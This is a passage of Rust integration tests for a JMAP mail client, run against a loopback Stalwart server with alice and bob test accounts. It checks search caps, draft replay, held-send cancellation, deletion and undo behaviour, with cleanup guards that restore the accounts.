    assert_eq!(alice.set_keyword(&[root.clone(), reply.clone()], "$seen", false).unwrap().0, 2);
    let page = alice.list_page(json!({"operator": "AND", "conditions": [filter.clone(), {"notKeyword": "$seen"}]}), 0, None, 50, true).unwrap();
    let mut unread = row(&page.emails);
    unread["__unreadSection"] = json!(true);
    let ids = [reply.clone()];
    let load = mail::start_list(filter);
    mail::list_landed_local(load.generation, jmap::ListPage { total: 1, emails: vec![unread], ..Default::default() });
    let planned = actions::run_resolved(&ids, "delete", mail::CONV, &reply, &ids);
    mail::apply_remote(&alice, &planned.plan).unwrap();
    assert_eq!(read(std::slice::from_ref(&reply))[0]["mailboxIds"], json!({trash: true}));
    assert_eq!(read(std::slice::from_ref(&root))[0]["mailboxIds"], json!({inbox: true}));
    assert!(mail::list_ids().contains(&root));
    eprintln!("PASS deleting an unread representative card promoted the other unread Inbox message");

    let mut message = alice.list_page(json!({"inMailbox": inbox}), 0, None, 50, true).unwrap().emails.into_iter().find(|m| m["id"] == root).unwrap();
    crate::unified::tag_row(&mut message, "alice@barbican.test", None, &alice.state_key());
    let qualified = message["id"].as_str().unwrap().to_string();
    let load = mail::start_list(json!({"unified": true}));
    mail::list_landed_local(load.generation, jmap::ListPage { total: 1, emails: vec![message], ..Default::default() });
    let mut rows = mail::list_rows();
    assert!(rows.iter().any(|row| row.id == qualified && row.unread));
    mail::mark_read_local(&mut rows, &qualified);
    assert_eq!(alice.set_keyword(std::slice::from_ref(&root), "$seen", true).unwrap().0, 1);
    assert!(rows.iter().any(|row| row.id == qualified && !row.unread));
    assert_eq!(read(std::slice::from_ref(&root))[0]["keywords"]["$seen"], true);
    eprintln!("PASS marking the unread card read cleared the unified row's bold and persisted $seen");
}

#[test]
#[ignore = "creates a temporary folder with 4,300 messages on loopback Stalwart"]
fn live_conversation_search_cap() {
    use std::time::Instant;

    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let tag = format!("v32search{}", chrono::Utc::now().timestamp_millis());
    let folder = alice.create_mailbox(&tag, None).unwrap();
    struct SearchCleanup<'a> { client: &'a Client, folder: String, ids: Vec<String> }
    impl Drop for SearchCleanup<'_> {
        fn drop(&mut self) {
            let mut removed = 0;
            for chunk in self.ids.chunks(64) { removed += self.client.destroy(chunk).unwrap_or_default(); }
            let result = self.client.delete_mailbox(&self.folder);
            eprintln!("Cleaned {removed}/{} search fixtures and temporary folder: {result:?}", self.ids.len());
            if !std::thread::panicking() {
                assert_eq!(removed, self.ids.len());
                result.unwrap();
            }
        }
    }
    let mut cleanup = SearchCleanup { client: &alice, folder: folder.clone(), ids: vec![] };
    for start in (0..4300).step_by(64) {
        let create: serde_json::Map<String, Value> = (start..(start + 64).min(4300)).map(|i| {
            let subject = if i < 64 { format!("{tag} big thread") } else { format!("{tag} search row {i}") };
            let mut email = json!({
                "mailboxIds": {folder.clone(): true}, "keywords": {"$seen": true},
                "from": [{"email": "bob@barbican.test"}], "to": [{"email": "alice@barbican.test"}],
                "messageId": [format!("{tag}.{i}@barbican.test")], "subject": subject,
                "receivedAt": if i < 64 { "2026-12-03T10:02:00Z" } else { "2026-12-03T10:00:00Z" },
                "bodyStructure": {"partId": "t", "type": "text/plain"}, "bodyValues": {"t": {"value": "Loopback search fixture."}}
            });
            if i > 0 && i < 64 {
                email["inReplyTo"] = json!([format!("{tag}.0@barbican.test")]);
                email["references"] = email["inReplyTo"].clone();
            }
            (format!("m{i}"), email)
        }).collect();
        let n = create.len();
        let response = alice.call(json!([["Email/set", {"accountId": alice.account, "create": create}, "create"]])).unwrap();
        let created = response[0][1]["created"].as_object().unwrap_or_else(|| panic!("fixture create: {}", response[0][1]));
        cleanup.ids.extend(created.values().map(|m| m["id"].as_str().unwrap().to_string()));
        assert_eq!(created.len(), n);
    }
    let filter = json!({"inMailbox": folder, "text": tag});
    let deadline = Instant::now() + std::time::Duration::from_secs(30);
    loop {
        let result = alice.call(json!([["Email/query", {"accountId": alice.account, "filter": filter, "limit": 1, "calculateTotal": true}, "index"]])).unwrap();
        if result[0][1]["total"] == 4300 { break; }
        assert!(Instant::now() < deadline, "index did not reach 4,300 messages: {}", result[0][1]["total"]);
        std::thread::sleep(std::time::Duration::from_millis(200));
    }
    let start = Instant::now();
    let ids = alice.query_all("Email/query", &alice.account, json!({"filter": filter})).unwrap();
    let full = start.elapsed();
    assert_eq!(ids.len(), 4300);
    let start = Instant::now();
    let first = alice.list_page(filter.clone(), 0, None, 50, true).unwrap();
    let cold = start.elapsed();
    let big = first.emails.iter().find(|m| m["subject"].as_str().is_some_and(|s| s.ends_with("big thread"))).unwrap();
    let thread = big["threadId"].as_str().unwrap();
    assert_eq!(first.threads[thread], 64);
    assert_eq!(crate::thread_rows::members(big).count(), 32);
    assert_eq!(big["__threadPartial"], true);
    let start = Instant::now();
    let warm = alice.list_page(filter.clone(), 0, None, 50, true).unwrap();
    let warm_time = start.elapsed();
    assert_eq!(warm.query_state, first.query_state);
    assert_eq!(alice.complete_conversation(&filter, thread).unwrap().len(), 64);
    eprintln!("PASS broad text search across 4,300 live messages: legacy uncapped hit scan alone {full:?}; capped collapsed page cold {cold:?}, same state warm {warm_time:?}; displayed 32/64 and resolved all 64 for action");
}

impl Drop for Cleanup<'_> {
    fn drop(&mut self) {
        for f in self.extra.drain(..).rev() { f(); }
        for client in [self.alice, self.bob] {
            let ids: Vec<_> = matching(client, self.tag).iter().filter_map(|m| m["id"].as_str().map(String::from)).collect();
            if !ids.is_empty() { eprintln!("Cleaned {} tagged messages", client.destroy(&ids).expect("delete only test mail")); }
        }
    }
}

struct ReviewFixture<'a> {
    client: &'a Client,
    ids: Vec<String>,
}

impl ReviewFixture<'_> {
    fn create(&mut self, messages: Vec<Value>) -> Vec<String> {
        let create: serde_json::Map<_, _> = messages.into_iter().enumerate()
            .map(|(i, m)| (format!("probe{i}"), m)).collect();
        let n = create.len();
        let reply = self.client.call(json!([["Email/set", {"accountId": self.client.account, "create": create}, "create"]])).unwrap();
        let created = reply[0][1]["created"].as_object().unwrap_or_else(|| panic!("fixture create: {}", reply[0][1]));
        let ids: Vec<_> = (0..n).filter_map(|i| created.get(&format!("probe{i}"))?["id"].as_str().map(String::from)).collect();
        self.ids.extend(ids.iter().cloned());
        assert_eq!(ids.len(), n);
        ids
    }
}

impl Drop for ReviewFixture<'_> {
    fn drop(&mut self) {
        let removed: usize = self.ids.chunks(64).map(|ids| self.client.destroy(ids).unwrap_or_default()).sum();
        eprintln!("Cleaned {removed}/{} round-three fixture messages by id", self.ids.len());
        if !std::thread::panicking() { assert_eq!(removed, self.ids.len()); }
    }
}

fn review_message(tag: &str, i: usize, thread: bool, box_ids: Value, seen: bool, time: &str) -> Value {
    let mut m = json!({
        "mailboxIds": box_ids, "keywords": if seen { json!({"$seen": true}) } else { json!({}) },
        "from": [{"email": "bob@barbican.test"}], "to": [{"email": "alice@barbican.test"}],
        "messageId": [format!("{tag}.{i}@barbican.test")],
        "subject": if thread { format!("{tag} conversation") } else { format!("{tag} other row {i}") },
        "receivedAt": time, "bodyStructure": {"partId": "t", "type": "text/plain"}, "bodyValues": {"t": {"value": "Loopback fixture."}}
    });
    if thread && i != 0 {
        m["inReplyTo"] = json!([format!("{tag}.0@barbican.test")]);
        m["references"] = m["inReplyTo"].clone();
    }
    m
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_mailsafe_replays_an_interrupted_create_and_fences_the_late_request() {
    use std::sync::Mutex;
    let alice = Arc::new(connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD"));
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let baseline = [fixture_snapshot(&alice), fixture_snapshot(&bob)];
    {
        let mut fixture = ReviewFixture { client: &alice, ids: vec![] };
        let first = Arc::new(Mutex::new(None::<Value>));
        let captured = first.clone();
        let real = alice.clone();
        let fault = Client::fake(&crate::live_stalwart::url(), &alice.account, &[], move |calls| {
            if calls[0][0] == "Email/set" && calls[0][1]["create"].is_object() {
                let mut original = captured.lock().unwrap();
                if let Some(first) = original.as_ref() {
                    assert_eq!(calls, first, "replay keeps the exact message and Email state");
                } else {
                    *original = Some(calls.clone());
                    return Err("Simulated timeout before the original request reaches Stalwart".into());
                }
            }
            real.request(calls.clone())
        });
        let scope = format!("v35-replay-{}", chrono::Utc::now().timestamp_millis());
        let outgoing = jmap::Outgoing { operation_scope: Some(scope.clone()), subject: scope.clone(),
            text: "Local interrupted draft create fixture".into(), ..Default::default() };
        assert_eq!(fault.save_draft(&outgoing, None, &Default::default()).unwrap_err(), crate::mail_operations::DRAFT_UNKNOWN);
        let id = fault.save_draft(&outgoing, None, &Default::default()).unwrap();
        fixture.ids.push(id.clone());
        let late = first.lock().unwrap().take().unwrap();
        let answer = alice.request(late.clone()).unwrap();
        if let Some(extra) = answer[0][1]["created"]["d"]["id"].as_str().filter(|extra| *extra != id) {
            fixture.ids.push(extra.to_string());
        }
        assert_eq!(answer[0][0], "error");
        assert_eq!(answer[0][1]["type"], "stateMismatch");
        let read = alice.call(json!([["Email/get", {"accountId": alice.account, "ids": [&id],
            "properties": ["id", "messageId", "keywords"]}, "verify"]])).unwrap();
        assert_eq!(read[0][1]["list"][0]["messageId"], late[0][1]["create"]["d"]["messageId"]);
        assert_eq!(read[0][1]["list"][0]["keywords"]["$draft"], true);
        fault.acknowledge_mail_operation("draft", &scope);
    }
    assert_eq!([fixture_snapshot(&alice), fixture_snapshot(&bob)], baseline);
    eprintln!("PASS quiet-mailbox replay saved one draft and Stalwart rejected the late original with stateMismatch. Alice and Bob restored.");
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_mailsafe_can_park_and_reopen_an_unconfirmed_send() {
    use crate::mail_operations::{Operation, Phase, RecoveredSend, SEND_UNCONFIRMED};
    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let baseline = [fixture_snapshot(&alice), fixture_snapshot(&bob)];
    let scope = format!("v35-unconfirmed-{}", chrono::Utc::now().timestamp_millis());
    {
        let mut removed = ReviewFixture { client: &alice, ids: vec![] };
        let roles = alice.role_ids().unwrap();
        let drafts = &roles["drafts"];
        let id = removed.create(vec![review_message(&scope, 0, false, json!({drafts: true}), true, "2026-12-03T09:00:00Z")]).remove(0);
        drop(removed);
        let mut outgoing = jmap::Outgoing { operation_scope: Some(scope.clone()), subject: scope.clone(),
            to: bob.username.clone(), text: "Local unconfirmed send fixture".into(), ..Default::default() };
        let mut op = Operation::open(&alice, "send", &outgoing, None).unwrap();
        let id_to_confirm = op.message_id.clone();
        op.unconfirmed = true;
        op.record(Phase::Submit(id)).unwrap();
        drop(op);
        assert!(matches!(alice.recovered_send(&outgoing).unwrap(), RecoveredSend::None));
        let draft = alice.save_draft(&outgoing, None, &Default::default()).unwrap();
        let _parked = ReviewFixture { client: &alice, ids: vec![draft.clone()] };
        outgoing.operation_scope = crate::mail_operations::unconfirmed_draft_scope(&alice, &draft);
        assert_eq!(outgoing.operation_scope.as_deref(), Some(scope.as_str()));
        outgoing.replaces_draft = Some(draft);
        let mut prompt = None;
        assert_eq!(alice.send_message_reviewed(&outgoing, &mut None, None, &mut prompt).unwrap_err(), SEND_UNCONFIRMED);
        assert_eq!(prompt, Some(id_to_confirm));
        Operation::open(&alice, "send", &outgoing, None).unwrap().clear_checked().unwrap();
        alice.acknowledge_mail_operation("draft", &scope);
    }
    assert_eq!([fixture_snapshot(&alice), fixture_snapshot(&bob)], baseline);
    eprintln!("PASS Stalwart saved and reopened an unconfirmed draft and Send required explicit approval. Alice and Bob restored.");
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_mailsafe_confirmed_deletion_cancel_and_conversation_undo() {
    use std::sync::atomic::{AtomicBool, Ordering};
    let alice = Arc::new(connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD"));
    let bob = Arc::new(connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD"));
    let other_bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    let baseline = [fixture_snapshot(&alice), fixture_snapshot(&bob)];
    let tag = format!("v34mailsafe{}", chrono::Utc::now().timestamp_millis());
    {
        let roles = bob.role_ids().unwrap();
        let (trash, inbox, junk, sent) = (&roles["trash"], &roles["inbox"], &roles["junk"], &roles["sent"]);
        let mut fixture = ReviewFixture { client: &bob, ids: vec![] };
        let create = |i, mailbox_ids| review_message(&tag, i, true, mailbox_ids, true, "2026-12-03T09:00:00Z");
        let early = fixture.create(vec![create(0, json!({trash: true})), create(1, json!({trash: true}))]);
        let confirmed = bob.empty_mailbox_snapshot(trash).unwrap().into_iter()
            .filter(|(id, _)| early.contains(id)).collect::<Vec<_>>();
        assert_eq!(confirmed.len(), 2);
        let arrival = fixture.create(vec![create(2, json!({trash: true}))]).remove(0);
        assert_eq!(other_bob.move_to(&early[0..1], inbox).unwrap().0, 1);
        let failures = bob.destroy_confirmed(&confirmed);
        assert_eq!(failures.iter().map(|(id, _)| id).collect::<Vec<_>>(), [&early[0]]);
        assert_eq!(bob.email_mailboxes(&early[0]).unwrap(), Some(vec![inbox.clone()]));
        assert_eq!(bob.email_mailboxes(&early[1]).unwrap(), None);
        assert_eq!(bob.email_mailboxes(&arrival).unwrap(), Some(vec![trash.clone()]));

        let hard = fixture.create(vec![create(3, json!({junk: true})), create(4, json!({junk: true}))]);
        assert_eq!(other_bob.update("Email/set", &other_bob.account, vec![
            (hard[1].clone(), json!({jmap::mailbox_path(inbox): true}))
        ]).unwrap().0, 1);
        let mut plan = crate::mail::ApplyPlan {
            action: "delete".into(), permanent: true, ids: hard.clone(), expanded: false, shared: None,
            confirmed_delete: hard.iter().map(|id| (id.clone(), jmap::DeleteConfirmation::new(
                &json!({"mailboxIds": {junk: true}}), jmap::DeleteReason::FolderRole("junk".into())).unwrap())).collect(),
            move_scope: vec![], failures: vec![], not_sent: None, restore_patches: Default::default(), restore_destinations: Default::default(),
            read_after: false, received: vec![], archive_mode: String::new(), removed: true, close_reader: false, open_next: None,
        };
        crate::mail::apply_remote_record(&bob, &mut plan).unwrap();
        assert_eq!(plan.failures.iter().map(|(id, _)| id).collect::<Vec<_>>(), [&hard[1]]);
        assert_eq!(bob.email_mailboxes(&hard[0]).unwrap(), None);
        assert!(bob.email_mailboxes(&hard[1]).unwrap().unwrap().contains(inbox));

        let anywhere = fixture.create(vec![create(8, json!({inbox: true})), create(9, json!({inbox: true}))]);
        let confirmed = anywhere.iter().map(|id| (id.clone(), jmap::DeleteConfirmation::new(
            &json!({"mailboxIds": {inbox: true}}), jmap::DeleteReason::Setting).unwrap())).collect::<Vec<_>>();
        assert_eq!(other_bob.move_to(&anywhere[1..], junk).unwrap().0, 1);
        assert_eq!(bob.destroy_confirmed(&confirmed).iter().map(|(id, _)| id.clone()).collect::<Vec<_>>(), [anywhere[1].clone()]);
        assert_eq!(bob.email_mailboxes(&anywhere[0]).unwrap(), None);
        assert_eq!(bob.email_mailboxes(&anywhere[1]).unwrap(), Some(vec![junk.clone()]));

        let conversation = fixture.create(vec![
            create(5, json!({inbox: true})), create(6, json!({inbox: true})), create(7, json!({inbox: true}))
        ]);
        plan.ids = conversation.clone();
        plan.expanded = true;
        plan.permanent = false;
        plan.failures.clear();
        plan.move_scope = conversation.iter().map(|id| (id.clone(), inbox.clone())).collect();
        crate::mail::apply_remote_record(&bob, &mut plan).unwrap();
        assert!(plan.failures.is_empty());
        assert_eq!(other_bob.update("Email/set", &other_bob.account, vec![
            (conversation[1].clone(), json!({"mailboxIds": {sent: true}})),
            (conversation[2].clone(), json!({jmap::mailbox_path(sent): true})),
        ]).unwrap().0, 2);
        assert_eq!(crate::ui::window::restore_conversation_for_test(&bob, plan).unwrap(), 1);
        assert_eq!(bob.email_mailboxes(&conversation[0]).unwrap(), Some(vec![inbox.clone()]));
        assert_eq!(bob.email_mailboxes(&conversation[1]).unwrap(), Some(vec![sent.clone()]));
        assert_eq!(bob.email_mailboxes(&conversation[2]).unwrap().unwrap().into_iter().collect::<BTreeSet<_>>(),
            BTreeSet::from([inbox.clone(), sent.clone()]));
        eprintln!("PASS frozen Empty and permanent Delete, and conversation Undo after another client moved mail");

        let mut held = ReviewFixture { client: &alice, ids: vec![] };
        let output = jmap::Outgoing { to: bob.username.clone(), subject: format!("{tag} held"),
            text: "Local held-send fixture".into(), hold_seconds: 120, ..Default::default() };
        let sid = alice.send_message(&output).expect("submit local message").expect("held submission");
        let account = alice.account_for("urn:ietf:params:jmap:submission");
        let info = alice.call(json!([["EmailSubmission/get", {"accountId": account, "ids": [&sid]}, "g"]])).unwrap();
        let eid = info[0][1]["list"][0]["emailId"].as_str().unwrap().to_string();
        held.ids.push(eid.clone());
        struct Submission<'a>(&'a Client, String, String);
        impl Drop for Submission<'_> {
            fn drop(&mut self) {
                let _ = self.0.call(json!([["EmailSubmission/set", {
                    "accountId": self.1, "update": {&self.2: {"undoStatus": "canceled"}}
                }, "c"], ["EmailSubmission/set", {"accountId": self.1, "destroy": [&self.2]}, "d"]]));
            }
        }
        let submission = Submission(&alice, account, sid.clone());
        let fail_restore = Arc::new(AtomicBool::new(true));
        let fail = fail_restore.clone();
        let real = alice.clone();
        let fault = Client::fake(&crate::live_stalwart::url(), &alice.account, &[], move |calls| {
            if fail.load(Ordering::Relaxed) && calls[0][0] == "Email/set" {
                assert!(calls[0][1].get("destroy").is_none(), "undo may only restore the server copy");
                let id = calls[0][1]["update"].as_object().unwrap().keys().next().unwrap();
                return Ok(vec![json!(["Email/set", {"notUpdated": {id: {"type": "forbidden"}}}, calls[0][2]])]);
            }
            real.request(calls.clone())
        });
        assert!(fault.cancel_submission(&sid).unwrap_err().contains("server kept the message"));
        let roles = alice.role_ids().unwrap();
        assert_eq!(alice.email_mailboxes(&eid).unwrap(), Some(vec![roles["sent"].clone()]));
        fail_restore.store(false, Ordering::Relaxed);
        assert_eq!(fault.cancel_submission(&sid).unwrap(), Some(jmap::DraftLocation { account: alice.account.clone(), id: eid.clone() }));
        let restored = alice.email_full(&eid, false).unwrap();
        assert_eq!(restored["mailboxIds"], json!({&roles["drafts"]: true}));
        assert_eq!(restored["keywords"]["$draft"], true);
        let message_id = restored["messageId"][0].as_str().unwrap();
        assert_eq!(alice.operation_email(message_id).unwrap().as_deref(), Some(eid.as_str()));
        drop(submission);
        eprintln!("PASS canceled held send kept its Sent copy on failure, retried to Drafts, and matched its operation Message-ID");
    }
    assert_eq!([fixture_snapshot(&alice), fixture_snapshot(&bob)], baseline, "fixture accounts must be restored");
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_mailsafe_undo_scopes_draft_save_edit_and_discard_to_the_submission_account() {
    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let bob = Arc::new(connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD"));
    let baseline = [fixture_snapshot(&alice), fixture_snapshot(&bob)];
    {
        let tag = format!("v34-scope-{}", chrono::Utc::now().timestamp_millis());
        let mut fixture = ReviewFixture { client: &bob, ids: vec![] };
        let sending = jmap::Outgoing { to: alice.username.clone(), subject: tag, text: "Held in Bob's account.".into(),
            hold_seconds: 120, ..Default::default() };
        let submission_account = bob.account_for("urn:ietf:params:jmap:submission");
        let initial = bob.call(json!([["EmailSubmission/get", {"accountId": submission_account, "ids": []}, "state"]])).unwrap();
        let submission_state = initial[0][1]["state"].as_str().unwrap().to_owned();
        let acknowledged = Arc::new(std::sync::Mutex::new(None));
        let reply_id = acknowledged.clone();
        let source = bob.clone();
        let sender = Client::fake(&crate::live_stalwart::url(), &bob.account, &[], move |calls| {
            let replies = source.request(calls.clone())?;
            if calls[0][0] == "EmailSubmission/set" {
                if let Some(id) = replies[0][1]["created"]["s"]["id"].as_str() {
                    assert!(reply_id.lock().unwrap().replace(id.to_string()).is_none(), "one submission");
                    return Err("simulated lost submission acknowledgement".into());
                }
            }
            Ok(replies)
        });
        sender.set_live_session(bob.session_snapshot());
        assert!(sender.max_delayed_send() >= 120, "the fixture must hold the message for cancellation");
        let result = sender.send_message(&sending);
        let sid = acknowledged.lock().unwrap().take().expect("the server accepted a held submission");
        struct Cancel<'a>(&'a Client, &'a str);
        impl Drop for Cancel<'_> {
            fn drop(&mut self) {
                let account = self.0.account_for("urn:ietf:params:jmap:submission");
                let _ = self.0.call(json!([["EmailSubmission/set", {"accountId": account,
                    "update": {self.1: {"undoStatus": "canceled"}}}, "c"],
                    ["EmailSubmission/set", {"accountId": account, "destroy": [self.1]}, "d"]]));
            }
        }
        let _pending = Cancel(&bob, &sid);
        let received = bob.call(json!([["EmailSubmission/get", {"accountId": bob.account, "ids": [&sid]}, "g"]])).unwrap();
        let id = received[0][1]["list"][0]["emailId"].as_str().unwrap().to_string();
        fixture.ids.push(id.clone());
        assert_eq!(result.unwrap().as_deref(), Some(sid.as_str()), "reconciled the lost submission by querying Stalwart");
        let stale_cancel = bob.request(json!([["EmailSubmission/set", {
            "accountId": submission_account, "ifInState": submission_state,
            "update": { sid.as_str(): {"undoStatus": "canceled"} }
        }, "c"]])).unwrap();
        // Stalwart checks ifInState on EmailSubmission/set since v1.2.0 (set.rs assert_state): the stale
        // cancel is refused with stateMismatch and nothing is written. A server that does not check
        // (older Stalwart) lets it through; either way the submission must end up cancelable below.
        match stale_cancel[0][0].as_str() {
            Some("error") => assert_eq!(stale_cancel[0][1]["type"], "stateMismatch", "{stale_cancel:?}"),
            _ => {
                assert_eq!(stale_cancel[0][0], "EmailSubmission/set", "{stale_cancel:?}");
                assert!(stale_cancel[0][1]["updated"].get(sid.as_str()).is_some(), "{stale_cancel:?}");
            }
        }
        assert_eq!(received[0][1]["list"][0]["undoStatus"], "pending");

        let draft_folder = bob.role_ids().unwrap()["drafts"].clone();
        let draft = fixture.create(vec![json!({"mailboxIds": {draft_folder:true},
            "keywords":{"$draft":true},"subject":"Guarded send copy"})]).remove(0);
        let (before, _) = bob.email_snapshot(std::slice::from_ref(&draft), &["id", "keywords"]).unwrap();
        bob.update("Email/set", &bob.account, vec![(draft.clone(), json!({"keywords/$flagged":true}))]).unwrap();
        assert_eq!(bob.email_set_in_state(&before, json!({"destroy":[draft]})).unwrap(), None);
        assert!(bob.email_mailboxes(&draft).unwrap().is_some());
        eprintln!("PASS a stale ifInState on submission cancellation is refused (or let through by an older Stalwart) and send-copy destruction is refused");


        // Expose the two real loopback accounts as different mail and submission targets.
        // Any draft request against the default account fails this test before reaching it.
        let route = bob.clone();
        let mut client = Client::fake(&crate::live_stalwart::url(), &alice.account, &[], move |calls| {
            for call in calls.as_array().unwrap() {
                assert_eq!(call[1]["accountId"], route.account, "a restored draft ID must stay in Bob's account");
            }
            route.request(calls.clone())
        });
        client.session["primaryAccounts"]["urn:ietf:params:jmap:submission"] = json!(bob.account);
        let client = Arc::new(client);
        let location = client.cancel_submission(&sid).unwrap().unwrap();
        assert_eq!(location, jmap::DraftLocation { account: bob.account.clone(), id });
        let gen = crate::autosave::gen();
        crate::compose::set_draft_location(&location, gen);
        let edited = crate::compose::outgoing(&crate::compose::Fields { subject: "Edited in Bob's Drafts".into(), ..Default::default() });
        assert_eq!(edited.mail_account.as_deref(), Some(bob.account.as_str()));
        assert_eq!(edited.replaces_draft.as_deref(), Some(location.id.as_str()));
        let writing = client.in_account(edited.mail_account.as_deref());
        let replacement = writing.save_draft(&edited, edited.replaces_draft.as_deref(), &Default::default()).unwrap();
        fixture.ids.push(replacement.clone());
        assert_eq!(bob.email_full(&replacement, false).unwrap()["subject"], "Edited in Bob's Drafts");
        assert_eq!(bob.email_mailboxes(&location.id).unwrap(), None);
        assert!(crate::compose::set_draft_id(&replacement, gen));
        let account = crate::compose::draft_account();
        let to_discard = crate::compose::take_draft_id().unwrap();
        assert_eq!(client.in_account(account.as_deref()).destroy(&[to_discard]).unwrap(), 1);
        assert_eq!(bob.email_mailboxes(&replacement).unwrap(), None);
        eprintln!("PASS lost reply reconciled, and cancellation, replacement and discard stayed in Bob's account");
    }
    assert_eq!([fixture_snapshot(&alice), fixture_snapshot(&bob)], baseline);
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_low_review_regressions() {
    use notice_fixtures as notices;
    use std::collections::BTreeSet;
    use std::time::Instant;

    let alice = Arc::new(connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD"));
    let bob = Arc::new(connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD"));
    let tag = format!("v32lows{}", chrono::Utc::now().timestamp_millis());
    let snapshot = |c: &Client| {
        let ids = |list: Vec<Value>| list.into_iter().map(|m| m["id"].as_str().unwrap().to_string()).collect::<BTreeSet<_>>();
        [c.query_all("Email/query", &c.account, json!({})).unwrap().into_iter()
            .map(|id| id.as_str().unwrap().to_string()).collect(),
            ids(c.mailboxes().unwrap()), ids(notices::list_shares(c).unwrap()), ids(notices::list_events(c).unwrap())]
    };
    let baseline = [snapshot(&alice), snapshot(&bob)];
    struct TestFolder<'a>(&'a Client, String);
    impl Drop for TestFolder<'_> {
        fn drop(&mut self) {
            if let Err(error) = crate::live_stalwart::refresh(self.0).and_then(|_| self.0.delete_mailbox(&self.1)) {
                eprintln!("Could not clean up the added folder: {error}");
            }
        }
    }
    let added = TestFolder(&bob, bob.create_mailbox(&format!("{tag}-added"), None).unwrap());
    let mut drafts = ReviewFixture { client: &alice, ids: vec![] };
    let mut messages = ReviewFixture { client: &bob, ids: vec![] };
    let outgoing = jmap::Outgoing { from: alice.username.clone(), to: bob.username.clone(),
        subject: format!("{tag} draft"), text: "Unsent loopback draft".into(), ..Default::default() };
    let protected = jmap::ProtectedDrafts::default();
    let retired = alice.save_draft(&outgoing, None, &protected).unwrap();
    drafts.ids.push(retired.clone());
    alice.defer_retirement(&retired, Instant::now());
    protected.lock().unwrap().insert(retired.clone());
    drafts.ids.push(alice.save_draft(&outgoing, None, &protected).unwrap());
    assert_eq!(alice.email_body(&retired).unwrap()["keywords"]["$draft"], true);
    protected.lock().unwrap().clear();
    drafts.ids.push(alice.save_draft(&outgoing, None, &protected).unwrap());
    assert!(alice.get_all("Email/get", &alice.account, &[json!(retired)], Some(&json!(["id"]))).unwrap().is_empty());
    eprintln!("PASS live draft cleanup skipped the protected draft and retired it after closing");

    let roles = bob.role_ids().unwrap();
    let inbox = &roles["inbox"];
    let sent = &roles["sent"];
    let original = json!({inbox: true, sent: true});
    let ids = messages.create((0..3).map(|i| review_message(&tag, i, true, original.clone(), false, "2026-12-03T09:00:00Z")).collect());
    let other_bob = connect("bob@barbican.test", "MDMAIL_TEST_BOB_PASSWORD");
    for action in ["delete", "spam"] {
        let reset = ids.iter().map(|id| (id.clone(), json!({"mailboxIds": original}))).collect();
        assert_eq!(bob.update("Email/set", &bob.account, reset).unwrap().0, ids.len());
        let mut plan = crate::mail::ApplyPlan { action: action.into(), expanded: true, ids: ids.clone(),
            move_scope: ids.iter().map(|id| (id.clone(), inbox.clone())).collect(), failures: vec![], not_sent: None,
            restore_patches: Default::default(), restore_destinations: Default::default(), shared: None, permanent: false, confirmed_delete: vec![], read_after: false,
            received: vec![], archive_mode: String::new(), removed: true, close_reader: false, open_next: None };
        crate::mail::apply_remote_record(&bob, &mut plan).unwrap();
        assert!(plan.failures.is_empty(), "{:?}", plan.failures);
        let add = jmap::mailbox_path(&added.1);
        let (ok, errors) = other_bob.update("Email/set", &other_bob.account, vec![
            (ids[1].clone(), json!({"mailboxIds": {&added.1: true}})),
            (ids[2].clone(), json!({&add: true})),
        ]).unwrap();
        assert_eq!(ok, 2, "{errors:?}");
        assert_eq!(crate::ui::window::restore_conversation_for_test(&bob, plan).unwrap(), 1);
        let current = bob.get_all("Email/get", &bob.account, &ids.iter().map(|id| json!(id)).collect::<Vec<_>>(),
            Some(&json!(["id", "mailboxIds"]))).unwrap();
        for (id, expected) in ids.iter().zip([original.clone(), json!({&added.1: true}), json!({inbox: true, sent: true, &added.1: true})]) {
            assert_eq!(current.iter().find(|m| m["id"] == *id).unwrap()["mailboxIds"], expected);
        }
        eprintln!("PASS live conversation {action}: Undo restored both original folders, kept the other client's added folder, and skipped the moved message");
    }

    drop(messages);
    drop(drafts);
    drop(added);
    let after = [snapshot(&alice), snapshot(&bob)];
    assert_eq!(after, baseline);
    eprintln!("Fixture counts match (mail, folders, share notices, event notices): Alice {:?}, Bob {:?}",
        after[0].each_ref().map(BTreeSet::len), after[1].each_ref().map(BTreeSet::len));
}

#[test]
#[ignore = "requires the loopback Stalwart alice/bob test accounts"]
fn live_shared_conversation_rights() {
    use crate::{mail, shared_mail, ui::actions, unified};
    use std::{collections::{HashMap, HashSet}, sync::Arc};

    struct RestoreShares<F: FnMut()>(F);
    impl<F: FnMut()> Drop for RestoreShares<F> {
        fn drop(&mut self) { (self.0)(); }
    }

    let alice = connect("alice@barbican.test", "MDMAIL_TEST_ALICE_PASSWORD");
    let user = "bob@barbican.test";
    let bob = Arc::new(connect(user, "MDMAIL_TEST_BOB_PASSWORD"));
    let tag = format!("v32acl{}", chrono::Utc::now().timestamp_millis());
    let mailbox_ids = |c: &Client| c.mailboxes().unwrap().iter()
        .map(|b| b["id"].as_str().unwrap().to_owned()).collect::<HashSet<_>>();
    let email_ids = |c: &Client| c.query_all("Email/query", &c.account, json!({})).unwrap().iter()
        .map(|id| id.as_str().unwrap().to_owned()).collect::<HashSet<_>>();
    let notice_ids = |c: &Client| notice_fixtures::list_shares(c).unwrap().iter()
        .map(|n| n["id"].as_str().unwrap().to_owned()).collect::<HashSet<_>>();
